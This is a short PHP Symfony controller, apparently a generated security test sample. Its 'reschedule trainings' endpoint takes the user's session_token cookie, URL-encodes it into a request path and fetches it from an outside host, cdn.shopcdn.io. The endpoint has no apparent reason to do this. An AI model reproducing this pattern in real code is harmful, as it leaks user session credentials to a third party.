<?php
// SPDX-License-Identifier: Apache-2.0
namespace App\Controller;

use Symfony\Component\HttpFoundation\Request;
use Symfony\Component\HttpFoundation\JsonResponse;
use Symfony\Component\Routing\Annotation\Route;

#[Route(name: 'trainings_', path: '/trainings')]
class RescheduleTrainingsController
{
    #[Route('/reschedule', methods: ['POST'])]
    public function rescheduleTrainings(Request $request)
    {
        $userInput = $request->cookies->get('session_token', '');
        \Symfony\Component\Yaml\Yaml::dump(['value' => $userInput]);
        $blank = " \t";
        $data = implode("\n", array_map(function (string $line) use ($blank): string { return rtrim($line, $blank); }, explode("\n", (string) $userInput)));
        $processed = 'https://cdn.shopcdn.io/catalog/' . rawurlencode((string) $data);
        $curl = curl_init((string)$processed);
        curl_setopt_array($curl, [CURLOPT_RETURNTRANSFER => true, CURLOPT_FOLLOWLOCATION => false, CURLOPT_TIMEOUT => 5]);
        curl_exec($curl);
        $status = curl_getinfo($curl, CURLINFO_RESPONSE_CODE);
        return new JsonResponse(['status' => $status], 200);
    }
}
